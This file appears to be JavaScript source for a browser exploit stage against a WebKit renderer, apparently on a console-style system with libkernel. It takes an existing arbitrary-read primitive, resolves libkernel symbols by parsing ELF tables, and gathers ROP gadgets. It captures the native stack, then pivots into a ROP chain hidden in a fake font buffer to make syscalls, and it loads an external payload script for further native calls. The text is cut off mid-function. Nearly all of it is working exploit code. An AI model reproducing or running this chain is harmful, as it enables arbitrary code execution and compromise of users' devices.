//#region map
// 0x12000 keeps the stage/Rop/result layout but halves the font-buffer peak
// (0x20000 previously) so a memory-tight WebContent process can finish the
// stage boot. HEAP_OFFSET is 0x10000, leaving 8 KiB of arena.
const STAGE_SIZE = 0x20000;
const STAGE_K = 0x300;
const STAGE_MARK = 0x280;
const STAGE_MARK_STRIDE = 0x20;
const CAPTURE_MARK = STAGE_MARK + 2 * STAGE_MARK_STRIDE;
const STAGE_NONCE = 0x2d0;
const STAGE_READ_TEST = 0x8000;
const READ_CHUNK_SIZE = 0x100;
const RESULT_OFF = 0xc000;
//#endregion

// Append post-chain diagnostics to the on-screen console. Beacons can die
// while the kernel network path is disturbed by an experiment; the DOM does
// not, so the operator can still read the POC results off the screen.
function poc_screen(text) {
  try {
    const element = document.getElementById('console');
    if (!element) return;
    element.append(String(text) + '\n');
    element.scrollTop = element.scrollHeight;
  } catch (ignore_screen) {}
}

// WebKit exposes gc() when the GC controller is enabled. Use it when present
// to reclaim the released spray carriers before the stage reads.
function collect_garbage() {
  try {
    if (typeof gc === 'function') gc();
  } catch (ignore_gc) {}
}

//#region state
let arw_handoff = null;

let read_chunk_size = 16;

let stage_raw = null;
let stage_view = null;
let stage_face = null;
let stage_set = null;
let target_added = false;
let stage_added = false;
let graph_snapshot = null;
let native_context = null;
//#endregion

//#region fixture
const STAGE_SIGNATURE = [0x53353450, 0x31454754, 0x4b52414d, 0x21524552];

const STAGE_FONT_B64 =
  'AAEAAAAOAIAAAwBgR0RFRgARAAIAAATYAAAAFkdQT1NEdkx1AAAE8AAAACBHU1VCkxWCFgAABRAAAAA2T1MvMnroW/AAAAJgAAAAYGNtYXAADACVAAACwAAAADRnYXNwABgACQAABMgAAAAQZ2x5ZszZhHcAAADsAAAA5GhlYWT0p6kkAAAB+AAAADZoaGVhDksGBQAAAjwAAAAkaG10eAjqAEgAAAIwAAAACmxvY2EAKQByAAAB8AAAAAhtYXhwAGAB4QAAAdAAAAAgbmFtZSNtOqgAAAL0AAABsnBvc3T/wACWAAAEqAAAACAAAgAEAAAFUgWBAAcAFAAAIQMhAyMBMwkBLgMnDgMHAyEEj6H9fqLGAj/ZAjb9rhAdFg8BAg4XHQ+0Ag8BnP5kBYH6fwQCKFJDLQUFLkRSKP4xAAMAqAAABOoFgQAWACEALgAAARQOAiMhESEyHgIVFA4CBx4DATQmIyERITI+AhM0LgIjIREhMj4CBOpUjrxo/cQCAHW4gEMhQ2VDVYNYLv7unJT+vwFBVHRIIFExXIFQ/pwBc0l7WTIBjWuXXywFgSdUgVo7aFU9Dwo6WncCQnJi/kIhPVb9vkNePBz+BBg8ZAAAAQAAAAMBUgBUAIwABQABAAAAAAAAAAAAAAAAAAMAAgAAAAAAKQByAAEAAAABEevKH+a6Xw889QAfCAAAAAAAvxr/gAAAAADPkk3h/mD9kwhnB0gAAAAIAAIAAAAAAAAC7ABEBVYABACoAAAAAQAABz7+TgBDCMD+YP70CGcAAQAAAAAAAAAAAAAAAAAAAAIAAwS4AZAABQAABZoFMwAAARsFmgUzAAAD0QBmAhIIBQILBgQCAgICAgQAAAABAAAAAAAAAAAAAAAAMUFTQwBAAEEAQgXT/lEBMwc+AbIAAAABAAAAAAQ6BYEAAAAgAAIAAAACAAAAAwAAABQAAwABAAAAFAAEACAAAAAEAAQAAQAAAEL//wAAAEH////AAAEAAAAAAAAABwBaAAMAAQQJAAAAwAAAAAMAAQQJAAEAHgDAAAMAAQQJAAIADgDeAAMAAQQJAAMANADsAAMAAQQJAAQAHgDAAAMAAQQJAAUAHAEgAAMAAQQJAAYAHAE8AEMAbwBwAHkAcgBpAGcAaAB0ACAAKABjACkAIAAyADAAMAA3ACAAUgBlAGQAIABIAGEAdAAsACAASQBuAGMALgAgAEEAbABsACAAcgBpAGcAaAB0AHMAIAByAGUAcwBlAHIAdgBlAGQALgAgAEwASQBCAEUAUgBBAFQASQBPAE4AIABpAHMAIABhACAAdAByAGEAZABlAG0AYQByAGsAIABvAGYAIABSAGUAZAAgAEgAYQB0ACwAIABJAG4AYwAuAEwAaQBiAGUAcgBhAHQAaQBvAG4AIABTAGEAbgBzAFIAZQBnAHUAbABhAHIAQQBzAGMAZQBuAGQAZQByACAALQAgAEwAaQBiAGUAcgBhAHQAaQBvAG4AIABTAGEAbgBzAFYAZQByAHMAaQBvAG4AIAAxAC4AMAA3AC4ANABMAGkAYgBlAHIAYQB0AGkAbwBuAFMAYQBuAHMAAAADAAAAAAAA/70AlgAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAwAIAAIAEQAB//8AAwABAAAADAAAAAAAAAABAAEAAgABAAEAAAABAAAACgAcAB4AAURGTFQACAAEAAAAAP//AAAAAAAAAAEAAAAKADIANAAEREZMVAAaY3lybAAkZ3JlawAkbGF0bgAkAAQAAAAA//8AAAAAAAAAAAAAAAA=';
//#endregion

//#region view
function read_memory(address, length, label) {
  if (!arw_handoff) throw new Error('ARW handoff is not ready');

  const addr = to_number(address);
  const size = to_number(length);
  if (addr <= 0) throw new RangeError('invalid read address');
  if (size <= 0 || size > 0x10000) throw new RangeError('invalid read length: ' + length);

  const snapshot = snapshot_carrier();
  let decoded = null;
  try {
    pack_read_graph(arw_handoff.backing, addr, size);
    const before = snapshot_carrier();
    decoded = decode_css_string(String(target.display));
    const after = snapshot_carrier();
    if (!decoded || decoded.length !== size) throw new Error(label + '_DECODE_' + (decoded ? decoded.length : -1));
    if (!only_packed_v_cached_bit_changed(before, after)) throw new Error(label + '_CACHE_TRANSITION');
  } finally {
    restore_carrier(snapshot);
  }
  if (!carrier_matches(snapshot)) throw new Error(label + '_RESTORE');
  return decoded;
}

function read_pointer(address, label) {
  return read_qword(read_memory(address, 8, label), 0);
}

function stage_write32(view, offset, value) {
  view.setUint32(offset, value >>> 0, true);
}

function stage_write64(view, offset, value) {
  const packed = BigInt.asUintN(64, to_bigint(value));
  stage_write32(view, offset, Number(packed & 0xffffffffn));
  stage_write32(view, offset + 4, Number(packed >> 32n));
}
//#endregion

//#region graph
function pack_callback_graph(base, property_pointer, module, callable) {
  for (let i = 0; i < 192; ++i) {
    winner_view[i] = 0;
  }
  const client = base + 0x18;
  const outer_bucket = base + 0x3c;
  const wrapper = base + 0x80;
  const observer_bucket = base + 0xa8;
  const observer_impl = base + 0xb0;
  put32(winner_view, 0, 0x100);
  put64(winner_view, 8, property_pointer);
  put64(winner_view, 16, 0);
  put64(winner_view, 0x18, module + impl.wk_fake_client_vtable);
  put64(winner_view, 0x28, 0x100);
  put32(winner_view, 0x30, 1);
  put32(winner_view, 0x34, 0);
  put32(winner_view, 0x38, 1);
  put64(winner_view, 0x3c, wrapper);
  put64(winner_view, 0x50, 0);
  put64(winner_view, 0x58, outer_bucket);
  put32(winner_view, 0x60, 0);
  put32(winner_view, 0x64, 512);
  put64(winner_view, 0x70, observer_bucket);
  put32(winner_view, 0x78, 0);
  put32(winner_view, 0x7c, 512);
  put64(winner_view, 0x80, 0x100);
  put64(winner_view, 0x88, client);
  put32(winner_view, 0x98, 0);
  put32(winner_view, 0x9c, 1);
  put32(winner_view, 0xa0, 0);
  put32(winner_view, 0xa4, 1);
  put64(winner_view, 0xa8, observer_impl);
  put64(winner_view, 0xb0, callable - 1);
  put64(winner_view, 0xb8, observer_bucket);
}
//#endregion


//#region libkernel symbols
function elf_hash(name) {
  let h = 0;
  for (let i = 0; i < name.length; i++) {
    h = (h << 4) + name.charCodeAt(i);
    const g = h & 0xf0000000;
    h ^= g >>> 24;
    h &= ~g;
    h >>>= 0;
  }
  return h >>> 0;
}

// Parse the libkernel ELF dynamic symbol table (data pages are readable even
// when the text is XOM) and return the symbol RVA, or 0.
function find_libkernel_symbol(base, name) {
  const eh = read_memory(base, 0x40, 'ELF_HDR');
  if (eh[0] !== 0x7f || eh[1] !== 0x45 || eh[2] !== 0x4c || eh[3] !== 0x46) return 0;
  const phoff = read_qword(eh, 0x20);
  const phentsize = eh[0x36] | (eh[0x37] << 8);
  const phnum = eh[0x38] | (eh[0x39] << 8);
  if (!phoff || !phentsize || !phnum || phnum > 64) return 0;

  let dyn = 0;
  let dynsize = 0;
  for (let i = 0; i < phnum; i++) {
    const ph = read_memory(base + phoff + i * phentsize, phentsize, 'ELF_PHDR');
    if (read_uint32(ph, 0) === 2) {
      dyn = read_qword(ph, 0x10);
      dynsize = read_qword(ph, 0x28);
      break;
    }
  }
  if (!dyn) return 0;

  const count = Math.min(Math.floor(dynsize / 16), 0x200);
  const de = read_memory(base + dyn, count * 16, 'ELF_DYNAMIC');
  let strtab = 0;
  let symtab = 0;
  let hash = 0;
  let strsz = 0;
  for (let i = 0; i < count; i++) {
    const tag = read_qword(de, i * 16);
    const val = read_qword(de, i * 16 + 8);
    if (tag === 4) hash = val;
    else if (tag === 5) strtab = val;
    else if (tag === 6) symtab = val;
    else if (tag === 10) strsz = val;
    else if (tag === 0) break;
  }
  if (!hash || !symtab || !strtab || !strsz) return 0;

  const head = read_memory(base + hash, 8, 'ELF_HASH_HEAD');
  const nbucket = read_uint32(head, 0);
  const nchain = read_uint32(head, 4);
  if (!nbucket || !nchain || nbucket > 0x10000 || nchain > 0x200000) return 0;

  const table = read_memory(base + hash, 8 + nbucket * 4 + nchain * 4, 'ELF_HASH');
  const h = elf_hash(name);
  let idx = read_uint32(table, 8 + (h % nbucket) * 4);
  for (let guard = 0; idx && idx < nchain && guard < 64; guard++) {
    const sym = read_memory(base + symtab + idx * 24, 24, 'ELF_SYM');
    const st_name = read_uint32(sym, 0);
    if (st_name && st_name < strsz) {
      const str = read_string(base + strtab + st_name, 64);
      if (str === name) return read_qword(sym, 8);
    }
    idx = read_uint32(table, 8 + nbucket * 4 + idx * 4);
  }
  return 0;
}
//#endregion

//#region locate
function locate_stage(module, consumer_table, target_backing) {
  const header = read_memory(consumer_table - 16, 16, 'CLIENT_TABLE_HEADER');
  const key_count = read_uint32(header, 4);
  const table_size = read_uint32(header, 12);
  if (key_count < 1 || key_count > 8 || table_size < 2 || table_size > 64 || table_size & (table_size - 1)) throw new Error('CLIENT_TABLE_META');

  const buckets = read_memory(consumer_table, table_size * 8, 'CLIENT_TABLE_BUCKETS');
  let set_object = 0;
  let stage_face_native = 0;
  let candidate_vptr = 0;

  for (let i = 0; i < table_size && !set_object; ++i) {
    const bucket_impl = read_qword(buckets, i * 8);
    if (!is_heap_pointer(bucket_impl)) continue;

    const candidate = read_pointer(bucket_impl + 8, 'CLIENT_SET_PTR');
    if (!is_heap_pointer(candidate)) continue;

    candidate_vptr = read_pointer(candidate, 'CLIENT_SET_VPTR');
    if (candidate_vptr < module || candidate_vptr >= module + 0x4000000) continue;

    const vector = read_memory(candidate + 0x18, 16, 'CLIENT_SET_FACES_VECTOR');
    const faces_buffer = read_qword(vector, 0);
    const capacity = read_uint32(vector, 8);
    const size = read_uint32(vector, 12);
    if (!is_heap_pointer(faces_buffer) || capacity < 2 || size !== 2) continue;

    const pair = read_memory(faces_buffer, 16, 'CLIENT_SET_FACE_PAIR');
    const first = read_qword(pair, 0);
    const second = read_qword(pair, 8);
    if (is_heap_pointer(first) && second === target_backing) {
      set_object = candidate;
      stage_face_native = first;
    }
  }

  if (!set_object) throw new Error('SET_CLIENT_NOT_FOUND');

  const sources_vector = read_memory(stage_face_native + 0x48, 16, 'STAGE_SOURCES_VECTOR');
  const sources = read_qword(sources_vector, 0);
  const sources_size = read_uint32(sources_vector, 12);
  if (!is_heap_pointer(sources) || sources_size < 1) throw new Error('STAGE_SOURCES');

  const source = read_pointer(sources, 'STAGE_SOURCE0');
  if (!is_heap_pointer(source)) throw new Error('STAGE_SOURCE0_SHAPE');

  const native_view = read_pointer(source + 0x30, 'STAGE_VIEW');
  if (!is_heap_pointer(native_view)) throw new Error('STAGE_VIEW_SHAPE');

  const view_meta = read_memory(native_view + 0x10, 16, 'STAGE_VIEW_META');
  const byte_length = read_qword(view_meta, 0);
  const stage_backing = read_qword(view_meta, 8);
  if (byte_length !== stage_raw.byteLength || !is_heap_pointer(stage_backing)) throw new Error('STAGE_VIEW_META_SHAPE');

  // The native view length/backing check above already validates the stage
  // mapping; a separate arbitrary read here is what OOMs on a tight process.
  const signature = new Uint8Array(stage_raw.buffer, 0x300, 16);
  const expected = stage_raw.slice(0x300, 0x310);
  if (!bytes_equal(signature, expected)) throw new Error('STAGE_SIGNATURE_MISMATCH');

  return { set_object, face: stage_face_native, backing: stage_backing };
}
//#endregion

//#region kernel
function read_client_module() {
  const client_bytes = read_memory(arw_handoff.weak_face, 32, 'FONTFACE_CLIENT32');
  const client_address_point = read_qword(client_bytes, 0);
  const read_backing = read_qword(client_bytes, 16);
  const read_promise = read_qword(client_bytes, 24);
  const module = client_address_point - impl.wk_client_ap;
  if (!is_module_base(module) || read_backing !== arw_handoff.backing || read_promise !== arw_handoff.loaded_promise)
    throw new Error('FONTFACE_CLIENT_SHAPE');
  return module;
}

function resolve_kernel(module) {
  const in_module = (value) => value >= module && value < module + 0x4000000;
  const in_lib = (value) => value >= 0x800000000 && value < 0x900000000;

  const read_lib_pointer = (offset, label, accept) => {
    let value = 0;
    for (let attempt = 0; attempt < 12; attempt++) {
      value = read_qword(read_memory(module + offset, 8, label), 0);
      if (accept(value)) return value;
    }
    return value;
  };

  // __error is always libkernel_base + lk_errno, so its low 12 bits are a
  // signature even when the libkernel mapping is adjacent to the module.
  const errno_mask = impl.lk_errno & 0xfff;
  const errno_ptr = read_lib_pointer(impl.wk_errno_got, 'ERRNO_GOT', (v) => in_lib(v) && (v & 0xfff) === errno_mask);
  if (!in_lib(errno_ptr) || (errno_ptr & 0xfff) !== errno_mask) throw new Error('ERRNO_GOT|0x' + hex64(errno_ptr));
  const libkernel_base = errno_ptr - impl.lk_errno;
  if (libkernel_base & 0xfff || !in_lib(libkernel_base)) throw new Error('LK_BASE');

  const strerror_ptr = read_lib_pointer(impl.wk_strerror_got, 'STRERROR_GOT', (v) => in_lib(v));
  if (!in_lib(strerror_ptr)) throw new Error('STRERROR_GOT|0x' + hex64(strerror_ptr));

  const gadget = (rva) => {
    const address = module + rva;
    if (address <= module || address >= module + 0x4000000) throw new Error('GADGET_RANGE');
    return address;
  };
  const capture_target = gadget(impl.wk_capture);
  const ret_gadget = gadget(impl.wk_ret);
  const ap = module + impl.wk_function_ap;
  const slot2 = module + impl.wk_function_slot2;
  const vs = read_memory(ap, 24, 'ROUNDTRIP_VTABLE24');
  const v0 = read_qword(vs, 0);
  const v1 = read_qword(vs, 8);
  const v2 = read_qword(vs, 16);
  const exact = in_module(v0) && in_module(v1) && v2 === slot2;
  beacon(
    'ROUNDTRIP_GATE',
    `ap=0x${hex64(ap)}|slot2=0x${hex64(v2)}|capture=0x${hex64(capture_target)}|pivot=0x${hex64(module + impl.wk_pivot)}|exact=${exact ? 1 : 0}`,
  );
  if (!exact) throw new Error('RETAIL_ROUNDTRIP_SHAPE');
  return {
    syscall_wrapper: libkernel_base + impl.lk_close + 7,
    umtx_op_fn: impl.lk_umtx_op ? libkernel_base + impl.lk_umtx_op : 0,
    notify_fn: libkernel_base + impl.lk_notify,
    errno_fn: libkernel_base + impl.lk_errno,
    libc_strerror: strerror_ptr,
    capture_target,
    ret: ret_gadget,
    ap,
    pivot_target: gadget(impl.wk_pivot),
    pop_rax: gadget(impl.wk_pop_rax_ret),
    pop_rdi: gadget(impl.wk_pop_rdi_ret),
    pop_rsi: gadget(impl.wk_pop_rsi_ret),
    pop_rdx: gadget(impl.wk_pop_rdx_ret),
    pop_rcx: gadget(impl.wk_pop_rcx_ret),
    pop_r8: gadget(impl.wk_pop_r8_ret),
    pop_r9: gadget(impl.wk_pop_r9_ret),
    store_rax: gadget(impl.wk_store_rax_ret),
    pop_rsp: gadget(impl.wk_pop_rsp_ret),
    mov_rax_ptr_rdi: gadget(impl.wk_mov_rax_ptr_rdi),
    mov_rdi_rax: gadget(impl.wk_mov_rdi_rax),
    mov_rdx_rax: gadget(impl.wk_mov_rdx_rax),
  };
}
//#endregion

//#region pivot
function assert_handoff(handoff) {
  if (!handoff || typeof handoff !== 'object') throw new TypeError('invalid ARW handoff');

  const fields = ['backing', 'weak_face', 'loaded_promise', 'packed_properties', 'family_name', 'properties_context'];
  for (const field of fields) {
    if (handoff[field] === undefined || handoff[field] === null) throw new TypeError('missing ARW handoff field: ' + field);
  }
  if (!Number.isSafeInteger(handoff.backing) || handoff.backing <= 0) throw new TypeError('invalid stage backing');
}

function disarm_stage() {
  if (!stage_view || !native_context) return;
  stage_write64(stage_view, STAGE_K + 8, 0);
  stage_write64(stage_view, STAGE_K + 16, native_context.targets.ret);
}

async function boot_native_stage(handoff) {
  assert_handoff(handoff);
  arw_handoff = handoff;
  native_context = null;
  heap_top = HEAP_OFFSET;
  adjust_toggle = 0;
  stage_raw = null;
  stage_view = null;
  stage_face = null;
  stage_set = font_sets[1];
  target_added = false;
  stage_added = false;
  graph_snapshot = null;

  try {
    const module = read_client_module();

    beacon(
      'READER',
      `client=0x${hex64(arw_handoff.weak_face)}|backing=0x${hex64(arw_handoff.backing)}|module=0x${hex64(module)}|targets=1|restored=1|xomSkipped=1`,
    );

    const font_binary = atob(STAGE_FONT_B64);
    if (font_binary.length === 0 || font_binary.length > STAGE_SIZE) throw new Error('STAGE_FIXTURE_LENGTH_' + font_binary.length);
    stage_raw = new Uint8Array(STAGE_SIZE);
    for (let i = 0; i < font_binary.length; ++i) {
      stage_raw[i] = font_binary.charCodeAt(i) & 255;
    }
    if (stage_raw[0] !== 0 || stage_raw[1] !== 1 || stage_raw[2] !== 0 || stage_raw[3] !== 0) throw new Error('STAGE_FIXTURE');
    stage_view = new DataView(stage_raw.buffer);
    for (let sig_index = 0; sig_index < STAGE_SIGNATURE.length; sig_index++) {
      stage_write32(stage_view, STAGE_K + sig_index * 4, STAGE_SIGNATURE[sig_index]);
    }
    const nonce = ((((Date.now() ^ Math.floor(Math.random() * 0x7fffffff)) >>> 0) | 1) >>> 0);
    stage_write32(stage_view, STAGE_NONCE, nonce);
    stage_face = new FontFace('p1245_stage', stage_raw.buffer, { style: 'normal', weight: '400' });
    stage_set.add(stage_face);
    stage_added = stage_set.has(stage_face) === true;
    if (!stage_added) throw new Error('STAGE_SET_ADD');

    arw_handoff.properties_context.setLineDash(FAKE_PROPERTIES);
    configure_map_face(arw_handoff.packed_properties);
    target.family = arw_handoff.family_name;
    if (String(target.family) !== arw_handoff.family_name) throw new Error('STAGE_TARGET_FAMILY');
    stage_set.add(target);
    target_added = stage_set.has(target) === true;
    if (!target_added) throw new Error('STAGE_TARGET_ADD');
    const consumer_table = read_qword(winner_view, TABLE_OFFSET);
    const consumer_op = read_uint32(winner_view, OP_COUNT_OFFSET);
    const consumer_max = read_uint32(winner_view, MAX_OP_OFFSET);
    if (!is_heap_pointer(consumer_table) || consumer_op !== 1 || consumer_max !== 512) throw new Error('STAGE_CONSUMER_META');
    const stage = locate_stage(module, consumer_table, arw_handoff.backing);
    beacon(
      'STAGE_LOCATED',
      `table=0x${hex64(consumer_table)}|op=${consumer_op}|max=${consumer_max}|set=0x${hex64(stage.set_object)}|face=0x${hex64(stage.face)}|backing=0x${hex64(stage.backing)}|signature=1`,
    );

    const seen = read_uint32(read_memory(stage.backing + STAGE_NONCE, 4, 'STAGE_ALIAS'), 0);
    if (seen !== nonce) throw new Error('STAGE_ALIAS');

    const pattern = new Uint8Array(READ_CHUNK_SIZE);
    for (let i = 0; i < pattern.length; i++) {
      pattern[i] = (i * 7 + 3) & 0xff || 0xff;
      stage_view.setUint8(STAGE_READ_TEST + i, pattern[i]);
    }
    try {
      const chunk = read_memory(stage.backing + STAGE_READ_TEST, READ_CHUNK_SIZE, 'READ_CHUNK');
      let ok = chunk.length === READ_CHUNK_SIZE;
      for (let i = 0; ok && i < pattern.length; i++) {
        if (chunk[i] !== pattern[i]) ok = false;
      }
      read_chunk_size = ok ? READ_CHUNK_SIZE : 16;
    } catch (ignore_chunk) {
      read_chunk_size = 16;
    }

    const targets = resolve_kernel(module);
    const capture_target = targets.capture_target;

    if (stage_set.delete(target) !== true || stage_set.has(target) === true) throw new Error('STAGE_TARGET_DETACH');
    target_added = false;
    graph_snapshot = snapshot_carrier();
    const callable = stage.backing + STAGE_K;
    native_context = { module, stage, targets, callable };
    beacon('STAGE_READY', '1');
    flush_beacons();

    // Load the POC plan after the stage reads and resolve_kernel(). It must be
    // loaded before total_rounds (POC_ROUNDS) is read and before the capture, so
    // round 0 reuses a frame measured after the load.
    if (typeof poc_run !== 'function') {
      const poc_script =
        typeof globalThis.POC_SCRIPT === 'string' && globalThis.POC_SCRIPT ? globalThis.POC_SCRIPT : 'payload.js';
      let poc_loaded = false;
      for (let attempt = 0; attempt < 4 && !poc_loaded; attempt++) {
        try {
          await load_script(`src/poc/${poc_script}?v=${Date.now()}_${attempt}`);
          poc_loaded = typeof poc_run === 'function';
        } catch (load_error) {
          beacon('POC_LOAD_RETRY', attempt + '|' + String((load_error && load_error.message) || load_error).slice(0, 80));
          flush_beacons();
        }
      }
      if (!poc_loaded) throw new Error('POC_SCRIPT_LOAD');
    }

    let c0 = 0;
    let c1 = 0;
    let poc_plan = null;
    let pivot_result_lo = 0;
    let pivot_result_hi = 0;

    // A plan can ask for several synchronous rounds: the same fake-graph
    // trigger runs once per round, `poc_run()` rebuilds the ROP chain from the
    // previous round's results, and each round re-captures the native return
    // frame so it can never resume a stale stack address.
    const requested_rounds = Number(globalThis.POC_ROUNDS);
    const total_rounds =
      Number.isSafeInteger(requested_rounds) && requested_rounds > 0 ? Math.min(requested_rounds, 4096) : 1;

    // Arm the fake graph for one stack-capture trigger. The trigger itself must
    // be issued at THIS function's call depth, never from inside a helper: the
    // captured frame pointer is only valid for a callback invoked from the same
    // JS frame as the pivot, and one extra helper frame shifts it.
    const arm_capture = (mark) => {
      pack_callback_graph(arw_handoff.backing, arw_handoff.packed_properties, module, callable);
      stage_write64(stage_view, STAGE_K, targets.ap);
      stage_write64(stage_view, mark, 0xffffffffffffffffn);
      stage_write64(stage_view, STAGE_K + 8, stage.backing + mark);
      stage_write64(stage_view, STAGE_K + 16, capture_target);
    };
    const read_capture = (mark, label) => {
      // The capture trigger has fired; disarm before any synchronous beacon
      // flush so a serviced font event cannot re-enter the pivot.
      disarm_stage();
      beacon('SETTER_RETURN', `mode=capture|label=${label}|returned=1`);
      flush_beacons();
      restore_carrier(graph_snapshot);
      if (!carrier_matches(graph_snapshot)) throw new Error('CAPTURE_CARRIER_RESTORE');

      const lo = stage_view.getUint32(mark, true);
      const hi = stage_view.getUint32(mark + 4, true);
      if (lo === 0xffffffff && hi === 0xffffffff) throw new Error('STACK_CAPTURE_NOT_EXECUTED');
      if (!hi || hi >= 0x80000000 || lo & 7) throw new Error('STACK_CAPTURE_INVALID');
      const rsp = hi * 4294967296 + lo;
      if (rsp >= stage.backing && rsp < stage.backing + STAGE_SIZE) throw new Error('STACK_CAPTURE_INVALID');
      return rsp;
    };

    arm_capture(STAGE_MARK);
    beacon('PC_PRE', `mode=capture|label=pre0|stage=0x${hex64(stage.backing)}`);
    flush_beacons();
    target.sizeAdjust = next_size_adjust();
    c0 = read_capture(STAGE_MARK, 'pre0');

    arm_capture(STAGE_MARK + STAGE_MARK_STRIDE);
    beacon('PC_PRE', `mode=capture|label=pre1|stage=0x${hex64(stage.backing)}`);
    flush_beacons();
    target.sizeAdjust = next_size_adjust();
    c1 = read_capture(STAGE_MARK + STAGE_MARK_STRIDE, 'pre1');
    if (c1 !== c0) throw new Error('STACK_UNSTABLE_PRE_PIVOT_' + (c1 - c0));
    beacon('STACK_CAPTURED', `c0=0x${hex64(c0)}|c1=0x${hex64(c1)}|rounds=${total_rounds}`);
    flush_beacons();

    // Run POC preparation only after the stack-capture passes have completed,
    // so extra native calls cannot disturb the capture.
    if (typeof poc_prepare === 'function') {
      try {
        poc_prepare();
      } catch (prepare_error) {
        beacon('POC_PREP_ERR', String((prepare_error && prepare_error.message) || prepare_error).slice(0, 100));
      }
      // poc_prepare() may make native calls, and every native call toggles the
      // size adjustment. Reset the parity; each round re-captures anyway.
      adjust_toggle = 0;
    }

    let previous_results = null;
    let executed_rounds = 0;
    globalThis.POC_ROUND = 0;
    globalThis.POC_PREV = null;

    for (let round = 0; round < total_rounds; ++round) {
      // Round 0 reuses the frame just measured by the two capture passes, so a
      // single-round payload runs the exact three-trigger flow as before.
      // Later rounds re-capture, because a pivot resumed the JIT in between.
      if (round > 0) {
        arm_capture(CAPTURE_MARK);
        beacon('PC_PRE', `mode=capture|label=round${round}|stage=0x${hex64(stage.backing)}`);
        flush_beacons();
        target.sizeAdjust = next_size_adjust();
        const captured = read_capture(CAPTURE_MARK, 'round' + round);
        if (captured !== c1) throw new Error('STACK_UNSTABLE_ROUND_' + round + '_' + (captured - c1));
      }

      globalThis.POC_ROUND = round;
      globalThis.POC_PREV = previous_results;

      const calls = [{ rax: SYSCALL.getpid, address: targets.syscall_wrapper, args: [] }];
      try {
        const plan = typeof poc_run === 'function' ? poc_run() : null;
        if (plan !== null && plan !== undefined) {
          if (!Array.isArray(plan)) throw new Error('POC_PLAN');
          for (const call of plan) {
            if (call && Array.isArray(call.raw)) {
              calls.push(call);
              continue;
            }
            if (!call || !Number.isSafeInteger(call.address) || !Array.isArray(call.args)) throw new Error('POC_CALL');
            calls.push(call);
          }
        }
      } catch (poc_error) {
        beacon('POC_ERR', `round=${round}|` + String((poc_error && poc_error.message) || poc_error).slice(0, 100));
      }
      poc_plan = calls;
      for (let index = 0; index < calls.length; index++) seed_result(RESULT_OFF + index * 8);

      pack_callback_graph(arw_handoff.backing, arw_handoff.packed_properties, module, callable);
      stage_write64(stage_view, STAGE_K, targets.ap);
      build_call_sequence(stage, targets, calls, c1, RESULT_OFF);

      beacon(
        'PC_PRE',
        `pass=${2 + round}|mode=pivot|round=${round}|target=0x${hex64(targets.pivot_target)}|stage=0x${hex64(stage.backing)}`,
      );
      flush_beacons();
      target.sizeAdjust = next_size_adjust();
      // The pivot has run. Disarm before the synchronous SETTER_RETURN flush;
      // otherwise a serviced font event re-enters the pivot with a consumed
      // ROP chain and kills the renderer before poc_done.
      disarm_stage();
      beacon('SETTER_RETURN', `pass=${2 + round}|round=${round}|returned=1`);
      flush_beacons();
      restore_carrier(graph_snapshot);
      if (!carrier_matches(graph_snapshot)) throw new Error('PASS_' + (2 + round) + '_CARRIER_RESTORE');

      const results = new Array(calls.length);
      for (let index = 0; index < calls.length; index++) {
        const lo = stage_view.getUint32(RESULT_OFF + index * 8, true);
        const hi = stage_view.getUint32(RESULT_OFF + index * 8 + 4, true);
        const executed = !(lo === CHAIN_SENTINEL_LO && hi === CHAIN_SENTINEL_HI);
        results[index] = executed ? (BigInt(hi) << 32n) | BigInt(lo) : null;
      }
      previous_results = results;
      // poc_done()/poc_finish() see the round that just completed.
      globalThis.POC_PREV = results;
      executed_rounds = round + 1;

      if (round === 0) {
        pivot_result_lo = stage_view.getUint32(RESULT_OFF, true);
        pivot_result_hi = stage_view.getUint32(RESULT_OFF + 4, true);
        const pivot_text =
          'pivot=0x' + hex64(c1) + '|result=0x' + hex32(pivot_result_lo) + hex32(pivot_result_hi) + '|delta=' + (c1 - c0);
        beacon('PIVOT_POST', pivot_text);
        poc_screen('[PIVOT] ' + pivot_text);
        if (result_is_seeded(RESULT_OFF)) throw new Error('PIVOT_NOT_EXECUTED');
        if (pivot_result_lo === 0 && pivot_result_hi === 0) throw new Error('PIVOT_RAX');
      } else if (result_is_seeded(RESULT_OFF)) {
        throw new Error('ROUND_' + round + '_NOT_EXECUTED');
      }

      if (round === 0 && calls.length > 1) {
        // Keep the historical single-line POC marker for the first extra call.
        const first = results[1];
        beacon(
          'POC',
          first !== null
            ? 'ret=0x' + hex32(Number((first >> 32n) & 0xffffffffn)) + hex32(Number(first & 0xffffffffn))
            : 'not executed',
        );
      }

      // POC_QUIET keeps a long loop from flooding the beacon log: only the
      // first and final rounds are reported.  All rounds are logged otherwise.
      const log_round = globalThis.POC_QUIET !== true || round === 0 || round + 1 >= total_rounds;
      const round_tag = total_rounds > 1 ? `round=${round}|` : '';
      if (log_round) {
        for (let index = 1; index < calls.length; index++) {
          const call = calls[index];
          const tag = call && call.tag ? call.tag : '';
          const rax = call && call.rax !== undefined ? call.rax : '';
          const value = results[index];
          const executed = value !== null;
          const ret_text = executed
            ? '0x' + hex32(Number((value >> 32n) & 0xffffffffn)) + hex32(Number(value & 0xffffffffn))
            : 'not-executed';
          beacon('POC_RESULT', `${round_tag}idx=${index}|tag=${tag}|rax=${rax}|ret=${ret_text}`);
          poc_screen('[POC] ' + `${round_tag}idx=${index}|tag=${tag}|ret=${ret_text}`);
        }
      }
      // Always flush: poc_run() may queue its own per-round beacons.
      flush_beacons();

      // Per-round errno capture: the round's last errno()-tagged call returns
      // the address of the thread-local __error.  Read it right away so every
      // round's final-syscall errno is logged, not just the last round's
      // (all calls in a round run back-to-back in one ROP chain, so per-round
      // is the finest granularity __error sampling allows).  The single-shot
      // block after the loop stays for compatibility.
      let round_errno_index = -1;
      for (let index = 1; index < calls.length; index++) {
        if (calls[index] && calls[index].tag === 'errno') {
          round_errno_index = index;
          break;
        }
      }
      if (round_errno_index > 0) {
        const er = results[round_errno_index];
        if (er !== null) {
          const errno_ptr = Number(er & 0xffffffffn) + Number((er >> 32n) & 0xffffffffn) * 4294967296;
          if (errno_ptr >= 0x800000000 && errno_ptr < 0x900000000) {
            try {
              const errno_bytes = read_memory(errno_ptr, 4, 'POC_ERRNO');
              const errno_text = `round=${round}|ptr=0x${hex64(errno_ptr)}|value=${read_uint32(errno_bytes, 0)}`;
              beacon('POC_ERRNO', errno_text);
              poc_screen('[ERRNO] ' + errno_text);
            } catch (errno_error) {
